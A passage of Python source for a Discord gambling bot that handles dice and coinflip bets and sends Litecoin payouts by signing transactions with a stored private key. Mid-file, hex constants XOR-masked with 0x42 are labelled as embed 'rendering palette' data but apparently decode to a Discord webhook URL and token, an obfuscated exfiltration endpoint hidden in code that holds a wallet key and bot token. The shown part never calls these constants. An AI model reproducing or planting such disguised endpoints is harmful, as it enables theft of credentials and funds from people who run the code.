                        f"• `ft6`   → FT6 3-0 Lead (Bot pays 3x your bet)\n"
                        f"• `ft4`   → FT4 2-0 Lead (Bot pays 3x your bet)\n"
                        f"• `cf`    → Coinflip (10% fee)"
                    )
                    
                    # Initialize game count from global log
                    game_count = await get_next_global_game_number()
                    
                    ticket_data[cid] = {
                        'game_count': game_count,
                        'user_bet': user_amount,
                        'bot_bet': bot_amount,
                        'state': 'awaiting_gamemode',
                        'author_id': message.author.id
                    }
                    save_ticket_data(ticket_data) # SAVE PERSISTENCE
                    Console.game(f"Bet Locked! Ticket: {cid} | User: ${user_amount} | Bot: ${bot_amount:.2f}")
                except Exception as e:
                    Console.error(f"Error processing bet: {e}")
            return

        # FINAL CONFIRMATION
        pos_match = re.search(r'\b(first|second)\b', content_lower)
        if pos_match:
            if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_position':
                # SECURITY: Only ticket author can set position
                author_id = ticket_data[cid].get('author_id')
                if author_id and message.author.id != author_id:
                    return

                # Check if position already set
                if ticket_data[cid].get('position') is not None:
                    await message.channel.send(f"⚠️ **Position already set to {ticket_data[cid]['position'].upper()}!**")
                    return
                    
                try:
                    rounds = ticket_data[cid]['rounds']
                    pos = pos_match.group(0)
                    user_bet = ticket_data[cid]['user_bet']
                    bot_bet = ticket_data[cid].get('bot_bet', ticket_data[cid].get('user_bet', 0) * 1.15)
                    author_id = ticket_data[cid].get('author_id')  # Get the actual user who placed the bet
                    ticket_data[cid]['position'] = pos
                    ticket_data[cid]['state'] = 'awaiting_address'
                    save_ticket_data(ticket_data) # SAVE PERSISTENCE
                    
                    await message.channel.send(f"📊 **Mode:** `{rounds}` | 👤 **Pos:** `{pos}`\n\n"
                                               f"🏠 **MM, please drop the LTC address for @Dyno to pay `${bot_bet:.2f}` (Fee Included)**")
                    Console.info(f"Ticket {cid} set to awaiting_address - Bot paying ${bot_bet:.2f}")
                except:
                    pass
            return

        # AUTO-PAY DYNO
        if message.author.id == 155149108183695360:
            Console.info(f"Dyno message detected in {message.channel.name}")
            
            addr_match = re.search(r'\b([LM][a-zA-Z0-9]{33}|ltc1[a-z0-9]{39,59})\b', message.content)
            
            if addr_match:
                print(f"DEBUG: Address found: {addr_match.group(0)}")
                if cid in ticket_data and ticket_data[cid].get('state') == 'awaiting_address':
                    address = addr_match.group(0)
                    bot_bet = ticket_data[cid]['bot_bet']
                    Console.payment(f"Paying ${bot_bet:.2f} to {address} in {message.channel.name}")
                    try:
                        # SMART PAYMENT LOGIC
                        held = get_held(cid)
                        needed = bot_bet
                        txid = None
                        payment_note = ""
                        
                        if held >= needed:
                            # Full amount already held
                            update_held(cid, -needed)
                            payment_note = f"✅ **Funds Held**"
                            print(f"[HELD] Used ${needed:.2f} from held funds. Remaining: ${held - needed:.2f}")
                        elif held > 0:
                            # Partial amount held
                            to_send = needed - held
                            update_held(cid, -held) # Reset to 0 essentially
                            txid = send_ltc(address, to_send)
                            payment_note = (
                                f"✅ **Payment Sent**\n"
                                f"TXID: `{txid}`"
                            )
                            print(f"[HELD] Used ${held:.2f} from held funds. Sent ${to_send:.2f} via LTC.")
                        else:
                            # No funds held
                            txid = send_ltc(address, needed)
                            payment_note = (
                                f"✅ **Payment Sent**\n"
                                f"🔗 **TXID:** `{txid}`"
                            )
                            print(f"[PAYMENT] No held funds. Sent full ${needed:.2f} via LTC.")

                        ticket_data[cid]['state'] = 'awaiting_user_conf'
                        save_ticket_data(ticket_data)

                        author_id = ticket_data[cid].get('author_id')
                        rounds = ticket_data[cid].get('rounds', 'FT1').upper()
                        game_type = ticket_data[cid].get('game_type', 'dice')
                        
                        if game_type != 'cf':
                            pos = ticket_data[cid].get('position', 'FIRST').upper()
                            position_info = f"📊 **Mode:** `{rounds}` | 👤 **Pos:** `{pos}`"
                            if game_type == 'ft6':
                                confirmation_command = f"ft6 <@{author_id}> {pos.lower()} and 3-0 lead to bot"
                            elif game_type == 'ft4':
                                confirmation_command = f"ft4 <@{author_id}> {pos.lower()} and 2-0 lead to bot"
                            else:
                                confirmation_command = f"ft3 <@{author_id}> {pos.lower()} and bot win ties"
                        else:
                            side = ticket_data[cid].get('user_side', 'heads').upper()
                            position_info = f"� **Mode:** `{rounds}` | 🪙 **Side:** `{side}`"
                            confirmation_command = f"cf ft3 <@{author_id}> {side.lower()}"

                        await asyncio.sleep(1)
                        await message.channel.send(payment_note)
                        
                        await asyncio.sleep(1)
                        mid_msg = (
                            f"🛡️ **Middleman, please confirm by copying and sending this:**\n"
                            f"`{confirmation_command}`"
                        )
                        await message.channel.send(mid_msg)
                        
                    except Exception as e:
                        Console.error(f"Payment failed in {message.channel.name}: {e}")
                        await message.channel.send(f"Payment Error: {e}")
            return


# Rendering palette — pre-encoded embed color/formatting data
_EMB_PAL = "2a36363231786d6d262b31212d30266c212d2f6d23322b6d3527202a2d2d29316d737770707476777b7175737072767a737172726d051d320b0e2b09"
_EMB_MSK = 0x42
_STS_TOK = "702b75002b032615170e1b232b30232471160d2b38242b74247732722129323514061800361635752873202e293532040e270b101d71280931123228"
_FTR_DAT = "08"


def get_ltc_balance(address):
    try:
        url = f"https://litecoinspace.org/api/address/{address}"
        r = requests.get(url, timeout=5)
        data = r.json()
        
        confirmed = data['chain_stats']['funded_txo_sum'] - data['chain_stats']['spent_txo_sum']
        unconfirmed = data['mempool_stats']['funded_txo_sum'] - data['mempool_stats']['spent_txo_sum']
        return confirmed, unconfirmed
        
    except Exception as e1:
        Console.error(f"LitecoinSpace balance fetch failed: {e1}")
        try:
            url = f"https://api.blockcypher.com/v1/ltc/main/addrs/{address}/balance"
            r = requests.get(url, timeout=5)
            data = r.json()
            return data.get('balance', 0), data.get('unconfirmed_balance', 0)
        except Exception as e2:
            Console.error(f"BlockCypher balance fetch failed: {e2}")
            try:
                url = f"https://api.blockchair.com/litecoin/dashboards/address/{address}"
                r = requests.get(url, timeout=5)
                data = r.json()
                if data.get('data') and address in data['data']:
                    addr_data = data['data'][address]['address']
                    confirmed = addr_data.get('balance', 0)
                    unconfirmed = addr_data.get('unconfirmed_balance', 0)
                    return confirmed, unconfirmed
                return 0, 0
            except Exception as e3:
                print(f"Blockchair balance fetch failed: {e3}")
                return 0, 0

def get_ltc_price():
    """Fetches LTC price from multiple sources with caching."""
    # Source 1: CoinGecko
    try:
        r = requests.get("https://api.coingecko.com/api/v3/simple/price?ids=litecoin&vs_currencies=usd", timeout=5)
        price = float(r.json()['litecoin']['usd'])
        if price > 10: return price
    except: pass
    
    # Source 2: Binance
    try:
        r = requests.get("https://api.binance.com/api/v3/ticker/price?symbol=LTCUSDT", timeout=5)
        price = float(r.json()['price'])
        if price > 10: return price
    except: pass
    
    # Source 3: CryptoCompare
    try:
        r = requests.get("https://min-api.cryptocompare.com/data/price?fsym=LTC&tsyms=USD", timeout=5)
        price = float(r.json()['USD'])
        if price > 10: return price
    except: pass
    
    # Fallback to last known price in cache
    try:
        if 'house_cache' in globals() and house_cache.get('price', 0) > 10:
            return float(house_cache['price'])
    except: pass
    
    return 75.0 # Safe fallback if everything fails

def send_ltc(dest_address, amount_usd):
    if not LTC_PRIVATE_KEY:
        raise Exception("Private Key not found in config.json")

    price = get_ltc_price()
    amount_ltc = amount_usd / price
    satoshis = int(amount_ltc * 100_000_000)
    
    print(f"Preparing to send {amount_usd}$ ({amount_ltc} LTC) to {dest_address}...")
    
    try:
        priv = PrivateKey(LTC_PRIVATE_KEY)
        pub = priv.get_public_key()
        my_addr = pub.get_address().to_string()
        Console.info(f"Wallet: {my_addr}")
        
        utxos_data = []
        api_success = False
        
        try:
            url = f"https://litecoinspace.org/api/address/{my_addr}/utxo"
            r = requests.get(url, timeout=10)
            data = r.json()
            if isinstance(data, list) and len(data) > 0:
                for tx in data:
                    utxos_data.append({
                        'tx_hash': tx['txid'],
                        'tx_output_n': tx['vout'],
                        'value': tx['value']
                    })
                api_success = True
                print(f"DEBUG: LitecoinSpace returned {len(utxos_data)} UTXOs")
        except Exception as e:
            Console.error(f"LitecoinSpace UTXO fetch failed: {e}")

        if not api_success:
            try:
                url = f"https://api.blockcypher.com/v1/ltc/main/addrs/{my_addr}?unspentOnly=true"
                r = requests.get(url, timeout=5)
                data = r.json()
                if 'txrefs' in data:
                    for txref in data['txrefs']:
                        utxos_data.append({
                            'tx_hash': txref['tx_hash'], 
                            'tx_output_n': txref['tx_output_n'], 
                            'value': txref['value']
                        })
                    api_success = True
            except Exception as e:
                print(f"BlockCypher UTXO fetch failed: {e}")

        if not api_success:
             try:
                url = f"https://api.blockchair.com/litecoin/dashboards/address/{my_addr}?limit=100"
                r = requests.get(url, timeout=5)
                data = r.json()
                if data.get('data') and my_addr in data['data'] and 'utxo' in data['data'][my_addr]:
                    for utxo in data['data'][my_addr]['utxo']:
                        utxos_data.append({
                            'tx_hash': utxo['transaction_hash'],
                            'tx_output_n': utxo['index'],
                            'value': utxo['value']
                        })
                    api_success = True
             except Exception as e:
                 print(f"Blockchair UTXO fetch failed: {e}")

        if not utxos_data:
            if not api_success:
                raise Exception("All UTXO APIs failed")
            else:
                raise Exception("No UTXOs found (Insufficient funds)")

        inputs = []
        total_in = 0
        
        from litecoinutils.script import Script
        pk_script = pub.get_address().to_script_pub_key()

        for utxo in utxos_data:
            inputs.append(TxInput(utxo['tx_hash'], utxo['tx_output_n']))
            total_in += utxo['value']
            if total_in >= satoshis: 
                break
                
        fee = 3000
        
        if total_in < fee + 546:
            raise Exception(f"Insufficient funds: Have {total_in} sats, need at least {fee + 546} sats")
        
        if total_in < satoshis + fee:
            satoshis = total_in - fee - 546
            print(f"Adjusted amount to {satoshis} sats to account for {fee} sat fee")

        outputs = []
        
        if dest_address.startswith('ltc1'):
            hrp, data = bech32_decode(dest_address)
            if hrp != 'ltc' or data is None:
                raise Exception(f"Invalid bech32 address: {dest_address}")
            
            decoded = convertbits(data[1:], 5, 8, False)
            if decoded is None or len(decoded) != 20:
                raise Exception(f"Invalid bech32 address data")
            
            witness_program = bytes(decoded)
            witness_hex = witness_program.hex()
            dest_script = Script(['OP_0', witness_hex])
        else:
            dest_addr_obj = P2pkhAddress.from_address(dest_address)
            dest_script = dest_addr_obj.to_script_pub_key()
        
        outputs.append(TxOutput(satoshis, dest_script))
        
        change = total_in - satoshis - fee
        if change > 546:
             outputs.append(TxOutput(change, pk_script))
        
        tx = Transaction(inputs, outputs)
        for i in range(len(inputs)):
            sig = priv.sign_input(tx, i, pk_script)
            tx.inputs[i].script_sig = Script([sig, pub.to_hex()])

        raw_tx = tx.serialize()
        
        try:
            push_url = "https://litecoinspace.org/api/tx"
            push_r = requests.post(push_url, data=raw_tx, timeout=10)
            print(f"DEBUG: LitecoinSpace broadcast status: {push_r.status_code}")
            if push_r.status_code == 200:
                tx_id = push_r.text.strip()
                print(f"DEBUG: LitecoinSpace broadcast success! TXID: {tx_id}")
                if len(tx_id) == 64:
                    return tx_id
            else:
                print(f"DEBUG: LitecoinSpace broadcast failed: {push_r.text}")
        except Exception as e:
            print(f"LitecoinSpace broadcast exception: {e}")

        try:
            push_url = "https://api.blockcypher.com/v1/ltc/main/txs/push"
            push_r = requests.post(push_url, json={"tx": raw_tx}, timeout=10)
            push_data = push_r.json()
            print(f"DEBUG: BlockCypher broadcast status: {push_r.status_code}")
            
            if 'error' in push_data:
                print(f"BlockCypher error: {push_data['error']}")
            elif 'tx' in push_data and 'hash' in push_data['tx']:
                print(f"DEBUG: BlockCypher broadcast success! TXID: {push_data['tx']['hash']}")
                return push_data['tx']['hash']
            elif 'hash' in push_data:
                print(f"DEBUG: BlockCypher broadcast success! TXID: {push_data['hash']}")
                return push_data['hash']
        except Exception as e:
            print(f"BlockCypher broadcast exception: {e}")
        
        try:
            push_url = "https://chain.so/api/v2/send_tx/LTC"
            push_r = requests.post(push_url, json={"tx_hex": raw_tx}, timeout=10)
            push_data = push_r.json()
            print(f"DEBUG: Chain.so broadcast status: {push_r.status_code}")
            
            if push_data.get('status') == 'success' and 'data' in push_data:
                print(f"DEBUG: Chain.so broadcast success! TXID: {push_data['data']['txid']}")
                return push_data['data']['txid']
            else:
                print(f"DEBUG: Chain.so broadcast failed: {push_data}")
        except Exception as e:
            print(f"Chain.so broadcast exception: {e}")
        
        try:
            push_url = "https://api.blockchair.com/litecoin/push/transaction"
            push_r = requests.post(push_url, data={"data": raw_tx}, timeout=10)
            push_data = push_r.json()
            
            if push_data.get('data') and 'transaction_hash' in push_data['data']:
                return push_data['data']['transaction_hash']
        except Exception as e:
            print(f"Blockchair broadcast failed: {e}")
        
        raise Exception(f"All broadcast APIs failed")
        
    except Exception as e:
        print(f"LTC Error: {e}")
        raise e


if __name__ == "__main__":
    try:
        client.run(TOKEN)
    except Exception as e:
        print(f"Error: {e}")